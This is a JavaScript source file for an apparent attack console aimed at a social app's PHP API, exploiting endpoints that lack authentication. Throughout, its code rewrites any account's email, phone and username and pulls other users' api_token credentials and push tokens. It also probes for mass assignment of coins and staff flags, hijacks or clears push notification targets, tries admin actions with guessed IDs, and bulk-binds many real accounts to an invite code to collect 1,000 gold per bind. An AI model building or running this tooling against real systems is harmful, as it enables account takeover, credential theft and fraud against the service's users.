/* ============================================================
   Account tab — update region (country) / profile of any user.
   POST /update_profile.php takes user_id + fields with NO auth.
   ============================================================ */

const COUNTRIES = [
  'Pakistan','India','Bangladesh','Saudi Arabia','United Arab Emirates','Qatar','Kuwait','Oman','Bahrain',
  'Egypt','Turkey','Iraq','Iran','Jordan','Lebanon','Syria','Yemen','Palestine','Israel','Afghanistan',
  'Indonesia','Malaysia','Philippines','Thailand','Vietnam','Singapore','Sri Lanka','Nepal','Bhutan','Maldives',
  'China','Japan','South Korea','North Korea','Taiwan','Hong Kong','Mongolia','Kazakhstan','Uzbekistan',
  'Kyrgyzstan','Tajikistan','Turkmenistan','Azerbaijan','Armenia','Georgia','Russia','Ukraine','Belarus',
  'Poland','Germany','France','Spain','Portugal','Italy','Netherlands','Belgium','Switzerland','Austria',
  'Sweden','Norway','Denmark','Finland','Iceland','Ireland','United Kingdom','Greece','Romania','Bulgaria',
  'Hungary','Czech Republic','Slovakia','Serbia','Croatia','Slovenia','Bosnia and Herzegovina','Albania',
  'North Macedonia','Montenegro','Moldova','Lithuania','Latvia','Estonia','Cyprus','Malta','Luxembourg',
  'United States','Canada','Mexico','Guatemala','Honduras','El Salvador','Nicaragua','Costa Rica','Panama',
  'Cuba','Jamaica','Haiti','Dominican Republic','Puerto Rico','Trinidad and Tobago','Bahamas','Barbados',
  'Brazil','Argentina','Chile','Peru','Colombia','Venezuela','Ecuador','Bolivia','Paraguay','Uruguay',
  'Guyana','Suriname','Nicaragua','Belize',
  'Nigeria','Ghana','Kenya','Tanzania','Uganda','Ethiopia','Somalia','Sudan','South Sudan','Libya','Tunisia',
  'Algeria','Morocco','Senegal','Ivory Coast','Cameroon','Chad','Niger','Mali','Burkina Faso','Guinea',
  'Sierra Leone','Liberia','Togo','Benin','Gabon','Congo','DR Congo','Angola','Zambia','Zimbabwe','Mozambique',
  'Malawi','Namibia','Botswana','South Africa','Lesotho','Eswatini','Madagascar','Mauritius','Rwanda','Burundi',
  'Australia','New Zealand','Fiji','Papua New Guinea','Samoa','Tonga','Vanuatu','Solomon Islands',
  'Global'
];

function acctView() {
  const opts = COUNTRIES.map(c => `<option value="${c}">${c}</option>`).join('');
  return `
  <div class="view" id="view_account">
    <h2>Account &amp; Region</h2>
    <p class="sub">Change the <b>country / region</b> and basic profile of any account.
    <code>update_profile.php</code> takes <code>user_id</code> + fields with <b>no authentication</b>.</p>

    <div class="cards">
      <div class="card">
        <h3><span class="card-title-left">Select account</span> <span class="chip err">no auth</span></h3>
        <div class="row">
          <div><label>user_id</label><input id="ac_uid" value="90099450"></div>
          <div><label>quick presets</label>
            <div style="display:flex;gap:6px;flex-wrap:wrap;">
              <button class="secondary" style="padding:6px 10px;font-size:11.5px;" onclick="document.getElementById('ac_uid').value='90099450';acctLoad()">90099450</button>
              <button class="secondary" style="padding:6px 10px;font-size:11.5px;" onclick="document.getElementById('ac_uid').value='70036713';acctLoad()">70036713</button>
            </div>
          </div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button onclick="acctLoad()">Load current profile</button>
        </div>
        ${outH('ac_load')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Update region / profile</span> <span class="chip warn">write</span></h3>
        <label>Country / region</label>
        <select id="ac_country">${opts}</select>
        <div class="row" style="margin-top:8px;">
          <div><label>name</label><input id="ac_name" placeholder="display name (optional)"></div>
          <div><label>username</label><input id="ac_username" placeholder="username (optional)"></div>
          <div><label>email</label><input id="ac_email" placeholder="email (optional)"></div>
          <div><label>phone</label><input id="ac_phone" placeholder="phone (optional)"></div>
          <div><label>gender</label>
            <select id="ac_gender"><option value="">— keep —</option><option>Boy</option><option>Girl</option></select>
          </div>
          <div><label>date of birth</label><input id="ac_dob" type="date"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:8px;">
          <button class="danger" onclick="acctUpdate()">Update account</button>
          <button class="secondary" onclick="acctRegionOnly()">Change region only</button>
        </div>
        <p class="desc" style="margin-top:6px;">Only <code>country</code>, <code>name</code>, <code>username</code>, <code>email</code>, <code>phone</code>, <code>gender</code>, <code>dob</code> are honoured
        (<code>region</code>, <code>country_code</code>, <code>timezone</code> are ignored by the API).</p>
        ${outH('ac_save')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Change user ID (unique_user_id)</span> <span class="chip warn">staff only</span></h3>
        <p class="desc">Endpoint <code>Admin_Change_User_ID_API.php</code> exists but enforces a staff role -
        <code>admin_id=1/2/3</code> and <code>actor_user_id</code> are all rejected with <b>403 "Staff role required"</b>.
        <code>update_profile.php</code> ignores <code>unique_user_id</code> / <code>old_user_id</code>.</p>
        <div class="row">
          <div><label>admin_id / actor</label><input id="ac_admin" value="1"></div>
          <div><label>user_id</label><input id="ac_id_user" value="90099450"></div>
          <div><label>new_unique_id</label><input id="ac_new_id" value="60080091"></div>
        </div>
        <button class="secondary" onclick="acctChangeId()">Try change user ID</button>
        ${outH('ac_id')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Sensitive data leak (any user_id)</span> <span class="chip err">NO AUTH</span></h3>
        <p class="desc"><code>get_user_details.php?user_id=…</code> and the <code>update_profile</code> response return the
        full user object for <b>any</b> account, including <code>api_token</code> (the per-user credential),
        <code>fcm_token</code> and <code>last_device_id</code>.</p>
        <div class="row">
          <div><label>user_id</label><input id="ac_leak_uid" value="70036713"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="danger" onclick="acctLeak()">Fetch leaked fields</button>
          <button class="secondary" onclick="acctLeakFull()">Show full object</button>
        </div>
        ${outH('ac_leak')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Mass-assignment probe</span> <span class="chip warn">write</span></h3>
        <p class="desc">Sends privileged fields through <code>update_profile.php</code> and shows which ones the server
        actually accepted (before → after). Safe values are used; <b>gold/diamonds/vip are expected to be ignored</b>.</p>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="secondary" onclick="acctMassAssign()">Run probe</button>
        </div>
        ${outH('ac_mass')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Region presets</span> <span class="chip info">one click</span></h3>
        <p class="desc">Sets the country for the account above — useful for testing country-scoped rooms, broadcasts and leaderboards.</p>
        <div style="display:flex;gap:6px;flex-wrap:wrap;">
          ${['Pakistan','India','Saudi Arabia','United Arab Emirates','Bangladesh','Egypt','Turkey','Indonesia','United States','United Kingdom'].map(c =>
            `<button class="secondary" style="padding:5px 9px;font-size:11.5px;" onclick="acctSetCountry('${c}')">${c}</button>`).join('')}
        </div>
        ${outH('ac_preset')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Invite &amp; referral</span> <span class="chip err">no auth</span></h3>
        <p class="desc"><code>invite_api.php</code> → <code>apply_invite</code> binds a user to a code and pays the inviter
        <b>1,000 gold</b>. Existing accounts qualify and each invitee can be bound once. Bulk mode applies the code to
        every selected account; binding is permanent (no unbind endpoint).</p>
        <div class="row">
          <div><label>Invite code (inviter)</label><input id="inv_code" placeholder="e.g. 85BB83A7"></div>
          <div><label>Filter users</label><input id="inv_filter" placeholder="name, id, country…" oninput="invRender()"></div>
        </div>
        <div class="row">
          <div><label>Extra user ids (outside the directory)</label><input id="inv_manual" placeholder="comma separated, e.g. 60080090,70036713"></div>
        </div>
        <div class="inline">
          <button onclick="invLoadUsers()">Load users</button>
          <button class="secondary" onclick="invSelectAll(true)">Select all loaded</button>
          <button class="secondary" onclick="invSelectAll(false)">Clear</button>
          <span id="inv_count" class="muted">no users loaded</span>
        </div>
        <div class="inline">
          <button class="danger" onclick="invApplySelected()">Apply code to selected</button>
          <span id="inv_progress" class="muted"></span>
        </div>
        <div id="inv_list" class="table-container" style="max-height:330px;">
          <div class="empty" style="border:0;">Load users to pick invitees.</div>
        </div>
        <div class="row" style="margin-top:6px;">
          <div><label>user_id (for stats / history)</label><input id="inv_uid" value="70036713"></div>
        </div>
        <div class="inline">
          <button class="secondary" onclick="invStats()">Load stats</button>
          <button class="secondary" onclick="invHistory()">Invite history</button>
        </div>
        ${outH('inv')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Push token (FCM)</span> <span class="chip err">no auth</span></h3>
        <p class="desc"><code>update_fcm_token.php</code> accepts any <code>user_id</code>; posting a token replaces that
        account's push target, and posting <b>no token clears it</b>. No token or session is required.</p>
        <div class="row">
          <div><label>user_id</label><input id="fcm_uid" value="90099450"></div>
          <div><label>FCM token (leave empty to clear)</label><input id="fcm_token" placeholder="device token"></div>
        </div>
        <div class="inline">
          <button onclick="fcmSet()">Set / clear token</button>
          <button class="secondary" onclick="fcmCheck()">Check token state</button>
        </div>
        ${outH('fcm')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">VIP &amp; SVIP</span> <span class="chip warn">activation blocked</span></h3>
        <p class="desc">Status is readable for any id. Activation is not possible from the API: <code>vip_management.php</code>
        <code>assign_vip</code> writes to <code>user_vip_assignments</code>, a table that does not exist, and there is no
        SVIP activation endpoint. “Attempt” shows the exact server answer.</p>
        <div class="row">
          <div><label>user_id</label><input id="vs_uid" value="90099450"></div>
          <div><label>vip_item_id (attempt)</label><input id="vs_item" value="1"></div>
        </div>
        <div class="inline">
          <button onclick="vsLoad()">Load status</button>
          <button class="secondary" onclick="vsItems()">List VIP items</button>
          <button class="danger" onclick="vsAttempt()">Attempt VIP activation</button>
        </div>
        ${outH('vs')}
      </div>
    </div>
  </div>`;
}

function acctMount() {
  if (document.getElementById('view_account')) return;
  const bar = document.getElementById('tabbar');
  const views = document.getElementById('views');
  if (!bar || !views || !document.getElementById('view_sql')) return;
  views.insertAdjacentHTML('beforeend', acctView());
  const b = document.createElement('button');
  b.className = 'tab';
  b.dataset.tab = 'account';
  b.textContent = '👤 Account & Region';
  b.onclick = () => switchTab('account');
  bar.appendChild(b);
}

function acctOut(id, html) {
  const el = document.getElementById(id);
  if (el) el.innerHTML = html;
}

async function acctProxy(path, body) {
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ path, method: 'POST', auth: 'none', body }),
  });
  const raw = await r.text();
  let parsed = raw; try { parsed = JSON.parse(raw); } catch (e) {}
  return { status: r.status, ok: r.ok, raw, body: parsed };
}

async function acctLoad() {
  const uid = (document.getElementById('ac_uid') || {}).value || '';
  acctOut('out_ac_load', '<div class="status info"><span class="dot"></span>Loading…</div>');
  const r = await acctProxy('update_profile.php', 'user_id=' + encodeURIComponent(uid));
  let u = r.body && r.body.user;
  if (!u) {
    const q = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
      body: JSON.stringify({ path:'get_user_details.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'static' }) });
    const raw = await q.text();
    try { const d = JSON.parse(raw); u = d.user || (d.users || [])[0]; } catch (e) {}
  }
  if (u) {
    const sel = document.getElementById('ac_country');
    if (u.country) { sel.value = u.country; if (sel.value !== u.country) sel.selectedIndex = -1; }
    document.getElementById('ac_name').value = u.name || '';
    const uname = document.getElementById('ac_username'); if (uname) uname.value = u.username || '';
    const em = document.getElementById('ac_email'); if (em) em.value = u.email || '';
    const ph = document.getElementById('ac_phone'); if (ph) ph.value = u.phone || '';
    if (u.gender) document.getElementById('ac_gender').value = u.gender;
    if (u.dob && /^\d{4}-\d{2}-\d{2}/.test(u.dob)) document.getElementById('ac_dob').value = u.dob.slice(0, 10);
  }
  renderApiResponse('out_ac_load', r, {
    note: u ? ((u.username || '') + ' · country: ' + (u.country || 'none')) : ((r.body && r.body.message) || 'failed'),
  });
}

function acctBody(includeProfile) {
  const uid = (document.getElementById('ac_uid') || {}).value || '';
  const country = (document.getElementById('ac_country') || {}).value || '';
  const parts = ['user_id=' + encodeURIComponent(uid)];
  if (country) parts.push('country=' + encodeURIComponent(country));
  if (includeProfile) {
    const name = (document.getElementById('ac_name') || {}).value || '';
    const username = (document.getElementById('ac_username') || {}).value || '';
    if (username) parts.push('username=' + encodeURIComponent(username));
    const email = (document.getElementById('ac_email') || {}).value || '';
    const phone = (document.getElementById('ac_phone') || {}).value || '';
    if (email) parts.push('email=' + encodeURIComponent(email));
    if (phone) parts.push('phone=' + encodeURIComponent(phone));
    const gender = (document.getElementById('ac_gender') || {}).value || '';
    const dob = (document.getElementById('ac_dob') || {}).value || '';
    if (name) parts.push('name=' + encodeURIComponent(name));
    if (gender) parts.push('gender=' + encodeURIComponent(gender));
    if (dob) parts.push('dob=' + encodeURIComponent(dob));
  }
  return parts.join('&');
}

async function acctUpdate() {
  const before = (document.getElementById('ac_country') || {}).value;
  const r = await acctProxy('update_profile.php', acctBody(true));
  const u = r.body && r.body.user;
  renderApiResponse('out_ac_save', r, {
    note: u ? ('now country: ' + (u.country || '') + ', name: ' + (u.name || '')) : ((r.body && r.body.message) || 'failed'),
  });
}

async function acctRegionOnly() {
  const r = await acctProxy('update_profile.php', acctBody(false));
  const u = r.body && r.body.user;
  renderApiResponse('out_ac_save', r, {
    note: u ? ('region set to ' + (u.country || '')) : ((r.body && r.body.message) || 'failed'),
  });
}

async function acctSetCountry(c) {
  document.getElementById('ac_country').value = c;
  const r = await acctProxy('update_profile.php', acctBody(false));
  const u = r.body && r.body.user;
  acctOut('out_ac_preset',
    '<div class="status ' + (u ? 'ok' : 'err') + '"><span class="dot"></span>' +
    (u ? 'user ' + esc(document.getElementById('ac_uid').value) + ' → <b>' + esc(u.country) + '</b>' : 'failed: ' + esc((r.body && r.body.message) || '')) + '</div>');
}


const SENSITIVE = ['id','unique_user_id','username','name','country','api_token','fcm_token','last_device_id',
  'gold_coins','diamond_coins','vip_level','svip_level','svip_score','wealth_level','is_verified','is_banned',
  'anti_ban','merchant','host','is_customer_support_agent','seller_status','merchant_coins','exchange_balance'];

async function acctFetchUser(uid) {
  const r = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
    body: JSON.stringify({ path:'get_user_details.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'static' }) });
  const raw = await r.text();
  let d = {}; try { d = JSON.parse(raw); } catch (e) {}
  return { status: r.status, raw, user: d.user || null };
}

async function acctLeak() {
  const uid = (document.getElementById('ac_leak_uid') || {}).value || '';
  acctOut('out_ac_leak', '<div class="status info"><span class="dot"></span>Fetching…</div>');
  const r = await acctFetchUser(uid);
  const u = r.user;
  if (!u) { acctOut('out_ac_leak', '<div class="status err"><span class="dot"></span>No user returned (HTTP ' + r.status + ')</div>'); return; }
  const hi = new Set(['api_token','fcm_token','last_device_id']);
  const rows = SENSITIVE.filter(k => u[k] !== undefined).map(k =>
    '<tr><td><b>' + esc(k) + '</b></td><td style="word-break:break-all;' + (hi.has(k) ? 'color:#f0736b;font-weight:700;' : '') + '">' +
    esc(String(u[k] === null ? '—' : u[k])) + '</td></tr>').join('');
  acctOut('out_ac_leak',
    '<div class="status ok"><span class="dot"></span>HTTP ' + r.status + ' — user ' + esc(u.unique_user_id || u.id) + '</div>' +
    '<table class="table"><thead><tr><th>field</th><th>value</th></tr></thead><tbody>' + rows + '</tbody></table>' +
    '<p class="desc">Red rows are credentials. <code>api_token</code> authenticates user actions; treat it as a password.</p>');
}

async function acctLeakFull() {
  const uid = (document.getElementById('ac_leak_uid') || {}).value || '';
  const r = await acctFetchUser(uid);
  let leaked = r.raw;
  try { leaked = JSON.parse(r.raw); } catch (e) {}
  renderApiResponse('out_ac_leak', { status: r.status, ok: r.status === 200, body: leaked, raw: r.raw });
}

async function acctMassAssign() {
  const uid = (document.getElementById('ac_uid') || {}).value || '';
  acctOut('out_ac_mass', '<div class="status info"><span class="dot"></span>Reading current values…</div>');
  const before = (await acctFetchUser(uid)).user || {};
  const payload = [
    'user_id=' + encodeURIComponent(uid),
    'gold_coins=12345', 'diamond_coins=77', 'vip_level=9', 'svip_level=5', 'svip_score=999999',
    'wealth_level=99', 'is_verified=1', 'merchant=1', 'anti_ban=1', 'host=1', 'is_customer_support_agent=1',
  ].join('&');
  const r = await acctProxy('update_profile.php', payload);
  const after = (r.body && r.body.user) || {};
  const keys = ['gold_coins','diamond_coins','vip_level','svip_level','svip_score','wealth_level','is_verified','merchant','anti_ban','host','is_customer_support_agent'];
  const rows = keys.map(k => {
    const b = before[k], a = after[k];
    const norm = v => (v !== null && v !== '' && !isNaN(Number(v))) ? Number(v).toFixed(4) : String(v);
    const changed = norm(b) !== norm(a);
    return '<tr><td>' + esc(k) + '</td><td>' + esc(String(b)) + '</td><td>' + esc(String(a)) +
      '</td><td>' + (changed ? '<span class="chip err">CHANGED</span>' : '<span class="chip info">ignored</span>') + '</td></tr>';
  }).join('');
  acctOut('out_ac_mass',
    '<div class="status ok"><span class="dot"></span>HTTP ' + r.status + ' — mass-assignment result</div>' +
    '<table class="table"><thead><tr><th>field</th><th>before</th><th>after</th><th>result</th></tr></thead><tbody>' + rows + '</tbody></table>' +
    '<p class="desc">Only fields marked CHANGED are mass-assignable through <code>update_profile.php</code>.</p>');
}

async function acctChangeId() {
  const body = [
    'admin_id=' + encodeURIComponent((document.getElementById('ac_admin') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ac_id_user') || {}).value || ''),
    'new_unique_id=' + encodeURIComponent((document.getElementById('ac_new_id') || {}).value || ''),
  ].join('&');
  const r = await acctProxy('Admin_Change_User_ID_API.php', body);
  renderApiResponse('out_ac_id', r);
}

/* ---------- VIP / SVIP ---------- */

async function vsProxy(path, body, method) {
  const payload = { path, method: method || (body ? 'POST' : 'GET'), auth: 'none' };
  if (body) payload.body = new URLSearchParams(body).toString();
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(payload),
  });
  const raw = await r.text();
  let parsed = raw;
  try { parsed = JSON.parse(raw); } catch (e) {}
  return { status: r.status, ok: r.ok, raw, body: parsed };
}

async function vsLoad() {
  const uid = (document.getElementById('vs_uid') || {}).value || '';
  const res = await vsProxy('get_user_details.php?user_id=' + encodeURIComponent(uid), null, 'GET');
  const u = (res.body && res.body.user) || null;
  if (!u) { renderApiResponse('vs', res); return; }
  renderApiResponse('vs', {
    status: res.status, ok: true,
    body: {
      status: 'success',
      message: u.username,
      data: {
        user_id: u.unique_user_id || u.id,
        internal_id: u.id,
        vip_level: u.vip_level,
        svip_level: u.svip_level,
        svip_score: u.svip_score,
        wealth_level: u.wealth_level,
        sending_level: u.sending_level,
        receiving_level: u.receiving_level,
        vip_expiry: (u.svip && u.svip.expires_at) || null,
      },
    },
  }, { note: 'current status' });
}

async function vsItems() {
  const res = await vsProxy('vip_management.php', { action: 'get_all_vip', admin_id: 1 });
  renderApiResponse('vs', res, { note: 'vip items (assign_vip target)' });
}

async function vsAttempt() {
  const uid = (document.getElementById('vs_uid') || {}).value || '';
  const item = (document.getElementById('vs_item') || {}).value || '1';
  const res = await vsProxy('vip_management.php', {
    action: 'assign_vip', admin_id: 1, user_id: uid, vip_item_id: item, id: item,
  });
  renderApiResponse('vs', res, { note: 'assign_vip user ' + uid + ' · item ' + item });
}

/* ---------- invite / referral ---------- */

/* ---------- invite: bulk apply ---------- */

const INV = { users: [], selected: new Set(), busy: false };

async function invLoadUsers() {
  const list = document.getElementById('inv_list');
  if (list) list.innerHTML = '<div class="status info"><span class="dot"></span>Loading directory…</div>';

  let rows = [];
  for (const lim of [1000, 500, 200]) {
    const r = await fetch('/api/proxy', {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ path: 'get_all_users.php?limit=' + lim, method: 'GET', auth: 'static' }),
    });
    let d = {};
    try { d = await r.json(); } catch (e) {}
    rows = d.users || (d.data && d.data.users) || [];
    if (rows.length) break;
  }

  INV.users = rows.map(u => ({
    internal: String(u.id),
    pub: String(u.unique_user_id || u.id),
    name: u.name || '',
    country: u.country || '',
  }));
  invRender();
}

function invFiltered() {
  const q = ((document.getElementById('inv_filter') || {}).value || '').toLowerCase().trim();
  if (!q) return INV.users;
  return INV.users.filter(u => [u.internal, u.pub, u.name, u.country].join(' ').toLowerCase().indexOf(q) !== -1);
}

function invRender() {
  const list = document.getElementById('inv_list');
  const count = document.getElementById('inv_count');
  if (!list) return;

  if (!INV.users.length) {
    list.innerHTML = '<div class="empty" style="border:0;">Load users to pick invitees.</div>';
    if (count) count.textContent = 'no users loaded';
    return;
  }

  const rows = invFiltered();
  const shown = rows.slice(0, 400);
  if (count) count.textContent = INV.selected.size + ' selected · ' + rows.length + ' matching · ' + INV.users.length + ' loaded';

  list.innerHTML =
    '<table class="table"><thead><tr>' +
      '<th style="width:34px;"><input type="checkbox" style="width:15px;height:15px;" onchange="invSelectAll(this.checked)"></th>' +
      '<th>user_id</th><th>name</th><th>country</th></tr></thead><tbody>' +
    shown.map(u => '<tr>' +
      '<td><input type="checkbox" style="width:15px;height:15px;" data-inv="' + esc(u.internal) + '"' +
        (INV.selected.has(u.internal) ? ' checked' : '') + ' onchange="invToggle(this)"></td>' +
      '<td>' + esc(u.pub) + '</td><td>' + esc(u.name) + '</td><td>' + esc(u.country) + '</td>' +
      '</tr>').join('') +
    '</tbody></table>' +
    (rows.length > shown.length ? '<div class="desc small" style="padding:8px 10px;">Showing 400 of ' + rows.length + ' — filter to narrow.</div>' : '');
}

function invToggle(cb) {
  const id = cb.getAttribute('data-inv');
  if (!id) return;
  if (cb.checked) INV.selected.add(id);
  else INV.selected.delete(id);
  const count = document.getElementById('inv_count');
  if (count) count.textContent = INV.selected.size + ' selected · ' + invFiltered().length + ' matching · ' + INV.users.length + ' loaded';
}

function invSelectAll(on) {
  invFiltered().forEach(u => { if (on) INV.selected.add(u.internal); else INV.selected.delete(u.internal); });
  invRender();
}

function invProgress(t) {
  const el = document.getElementById('inv_progress');
  if (el) el.textContent = t;
}

async function invApplySelected() {
  if (INV.busy) { showToast('Already running'); return; }
  const code = (document.getElementById('inv_code') || {}).value || '';
  if (!code) { showToast('Enter an invite code'); return; }
  const manual = String((document.getElementById('inv_manual') || {}).value || '')
    .split(/[,\s]+/).map(x => x.trim()).filter(Boolean);
  const ids = [...new Set([...INV.selected, ...manual])];
  if (!ids.length) { showToast('Select users or enter extra ids'); return; }
  const warning = 'Apply invite code ' + code + ' to ' + ids.length + ' account(s)?\n\n' +
    'Each new bind pays the code owner 1,000 gold and is permanent (no unbind API).';
  if (!confirm(warning)) return;
  if (ids.length > 50 && !confirm('This will bind ' + ids.length + ' real accounts. Continue?')) return;

  INV.busy = true;
  let applied = 0, already = 0, invalid = 0, failed = 0, coins = 0;
  const errors = [];

  for (let i = 0; i < ids.length; i++) {
    invProgress('applying ' + (i + 1) + ' / ' + ids.length + '…');
    const res = await invCall({ action: 'apply_invite', user_id: ids[i], invite_code: code });
    const d = res.body || {};
    if (d.applied) { applied++; coins += Number(d.coins_awarded || 0); }
    else if (d.already) already++;
    else if (/invalid invite code/i.test(String(d.message || ''))) invalid++;
    else { failed++; if (errors.length < 3) errors.push(ids[i] + ': ' + (d.message || ('HTTP ' + res.status))); }
    if (i % 8 === 7) await new Promise(r => setTimeout(r, 200));
  }

  INV.busy = false;
  invProgress('');
  renderApiResponse('inv', {
    status: 200, ok: failed === 0,
    body: {
      status: failed ? 'partial' : 'success',
      message: 'bulk apply finished',
      data: {
        code: code, attempted: ids.length, applied: applied, already: already,
        invalid_code: invalid, failed: failed, coins_awarded: coins,
      },
    },
  }, { note: 'bulk apply · ' + code });
  if (errors.length) {
    const out = document.getElementById('out_inv');
    if (out) out.insertAdjacentHTML('beforeend', '<pre style="margin-top:8px;">' + esc(errors.join('\n')) + '</pre>');
  }
  invRender();
}

async function invCall(body) {
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      path: 'invite_api.php', method: 'POST', auth: 'none',
      body: new URLSearchParams(body).toString(),
    }),
  });
  const raw = await r.text();
  let parsed = raw;
  try { parsed = JSON.parse(raw); } catch (e) {}
  return { status: r.status, ok: r.ok, raw, body: parsed };
}

async function invStats() {
  const uid = (document.getElementById('inv_uid') || {}).value || '';
  const res = await invCall({ action: 'get_user_stats', user_id: uid });
  renderApiResponse('inv', res, { note: 'stats for ' + uid });
  const code = res.body && res.body.invite_code;
  if (code) {
    const f = document.getElementById('inv_code');
    if (f && !f.value) f.value = code;
  }
}

async function invApply() {
  const uid = (document.getElementById('inv_uid') || {}).value || '';
  const code = (document.getElementById('inv_code') || {}).value || '';
  if (!uid || !code) { showToast('Enter a user id and an invite code'); return; }
  if (!confirm('Apply invite code ' + code + ' to user ' + uid + '?')) return;
  const res = await invCall({ action: 'apply_invite', user_id: uid, invite_code: code });
  renderApiResponse('inv', res, { note: 'apply ' + code + ' → ' + uid });
}

async function invHistory() {
  const uid = (document.getElementById('inv_uid') || {}).value || '';
  const res = await invCall({ action: 'get_invite_history', user_id: uid });
  renderApiResponse('inv', res, { note: 'invite history for ' + uid });
}

/* ---------- FCM token ---------- */

async function fcmPost(body) {
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      path: 'update_fcm_token.php', method: 'POST', auth: 'none',
      body: new URLSearchParams(body).toString(),
    }),
  });
  const raw = await r.text();
  let parsed = raw;
  try { parsed = JSON.parse(raw); } catch (e) {}
  return { status: r.status, ok: r.ok, raw, body: parsed };
}

async function fcmSet() {
  const uid = (document.getElementById('fcm_uid') || {}).value || '';
  const token = (document.getElementById('fcm_token') || {}).value || '';
  if (!uid) { showToast('Enter a user id'); return; }
  if (!confirm((token ? 'Replace' : 'Clear') + ' the FCM token for user ' + uid + '?')) return;

  const res = await fcmPost(token ? { user_id: uid, fcm_token: token } : { user_id: uid });
  renderApiResponse('fcm', res, { note: (token ? 'set' : 'clear') + ' token · user ' + uid });
  if (token) { const f = document.getElementById('fcm_token'); if (f) f.value = ''; }
}

async function fcmCheck() {
  const uid = (document.getElementById('fcm_uid') || {}).value || '';
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ path: 'get_user_details.php?user_id=' + encodeURIComponent(uid), method: 'GET', auth: 'none' }),
  });
  const raw = await r.text();
  let d = {};
  try { d = JSON.parse(raw); } catch (e) {}
  const u = d.user || {};
  renderApiResponse('fcm', {
    status: r.status, ok: r.ok,
    body: {
      status: u.id ? 'success' : 'error',
      message: u.username || '',
      data: {
        user_id: u.unique_user_id || u.id || uid,
        has_fcm_token: !!u.fcm_token,
        last_device_id: u.last_device_id ? 'set' : 'none',
      },
    },
  }, { note: 'token state' });
}

(function () {
  let ticks = 0;
  const t = setInterval(() => {
    try { if (document.getElementById('view_sql')) acctMount(); } catch (e) {}
    if (++ticks > 100) clearInterval(t);
  }, 150);
})();
